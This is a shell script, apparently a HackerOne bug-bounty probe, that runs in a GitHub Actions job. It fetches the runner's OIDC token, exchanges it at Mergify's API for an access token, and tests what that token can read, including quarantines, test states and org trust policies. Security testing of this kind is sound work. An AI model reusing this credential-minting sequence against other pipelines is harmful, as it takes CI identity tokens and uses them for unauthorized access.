#!/bin/sh
echo "ABOS-XD repo=$GITHUB_REPOSITORY event=$GITHUB_EVENT_NAME ref=$GITHUB_REF actor=$GITHUB_ACTOR"
printf 'ABOS-XD secret-sha %s len %s\n' "$(printf %s "$CANARY" | sha256sum | cut -c1-64)" "${#CANARY}"
if [ -z "$ACTIONS_ID_TOKEN_REQUEST_URL" ]; then echo "ABOS-XD no-id-token"; exit 0; fi
tok=$(curl -s -H "Authorization: bearer $ACTIONS_ID_TOKEN_REQUEST_TOKEN" "$ACTIONS_ID_TOKEN_REQUEST_URL&audience=https://api.mergify.com" | sed -n 's/.*"value":"\([^"]*\)".*/\1/p')
echo "ABOS-XD oidc-len=${#tok}"
printf '{"id_token":"%s"}' "$tok" > /tmp/b.json
code=$(curl -s -o /tmp/x -w '%{http_code}' -X POST "https://api.mergify.com/v1/ci/oidc/exchange" -H "Content-Type: application/json" -H "X-Bug-Bounty: HackerOne-abredhat" --data @/tmp/b.json)
echo "ABOS-XD exchange http=$code"
mt=$(sed -n 's/.*"token":"\([^"]*\)".*/\1/p' /tmp/x)
if [ -z "$mt" ]; then echo "ABOS-XD exchange-body=$(head -c 300 /tmp/x)"; exit 0; fi
echo "ABOS-XD minted sha=$(printf %s "$mt" | sha256sum | cut -c1-16) len=${#mt} expires=$(sed -n 's/.*"expires_in":\([0-9]*\).*/\1/p' /tmp/x)"
q=$(curl -s -o /tmp/q -w '%{http_code}' -H "Authorization: Bearer $mt" -H "X-Bug-Bounty: HackerOne-abredhat" "https://api.mergify.com/v1/ci/abredhat1111-lab/repositories/mq-lab5/quarantines")
echo "ABOS-XD quarantines http=$q body=$(head -c 200 /tmp/q)"
t=$(curl -s -o /tmp/t -w '%{http_code}' -H "Authorization: Bearer $mt" -H "X-Bug-Bounty: HackerOne-abredhat" "https://api.mergify.com/v1/ci/abredhat1111-lab/repositories/mq-lab5/test-states")
echo "ABOS-XD test-states http=$t body=$(head -c 200 /tmp/t)"
o=$(curl -s -o /tmp/o2 -w '%{http_code}' -H "Authorization: Bearer $mt" -H "X-Bug-Bounty: HackerOne-abredhat" "https://api.mergify.com/v1/ci/abredhat1111-lab/oidc/trust-policies")
echo "ABOS-XD org-scope http=$o body=$(head -c 160 /tmp/o2)"
c=$(curl -s -o /tmp/c -w '%{http_code}' -H "Authorization: Bearer mqt_abos_not_a_real_token" -H "X-Bug-Bounty: HackerOne-abredhat" "https://api.mergify.com/v1/ci/abredhat1111-lab/repositories/mq-lab5/quarantines")
echo "ABOS-XD control-token http=$c body=$(head -c 140 /tmp/c)"
